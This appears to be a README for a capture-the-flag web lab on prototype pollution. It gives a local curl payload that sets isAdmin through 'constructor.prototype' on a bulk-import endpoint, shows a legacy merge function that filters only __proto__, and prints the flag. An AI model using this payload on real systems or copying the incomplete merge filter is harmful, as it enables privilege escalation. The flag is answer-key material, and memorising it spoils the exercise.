# Parameter Type Confusion (Prototype Pollution) — Hard

**Category:** 07-api
**Flag:** `FLAG{proto_pollution_hard_ok}`

## Objective

The main settings endpoint blocks `__proto__`, `constructor`, AND
`prototype` at every level now — genuinely closed. A newer "bulk
import" feature doesn't use that function.

## Run

```bash
./run.sh   # port 15503
```

## Curl

```bash
curl -s -X POST http://localhost:15503/api/settings/import \
  -H 'Content-Type: application/json' \
  -d '{"constructor":{"prototype":{"isAdmin":true}}}'

curl -s http://localhost:15503/api/admin/check
```

## The Bug

```js
function mergeLegacy(target, source) {   // 🚨 an older copy of the merge function, only knows about __proto__
  if (key === '__proto__') continue;
  ...
}
app.post('/api/settings/import', (req, res) => { mergeLegacy(settingsStore, req.body || {}); ... });
```

Fixing the vulnerable FUNCTION doesn't fix every CALL SITE — a second
endpoint, added for a convenience feature, quietly kept using the
original, unpatched implementation instead of the hardened one right
next to it.
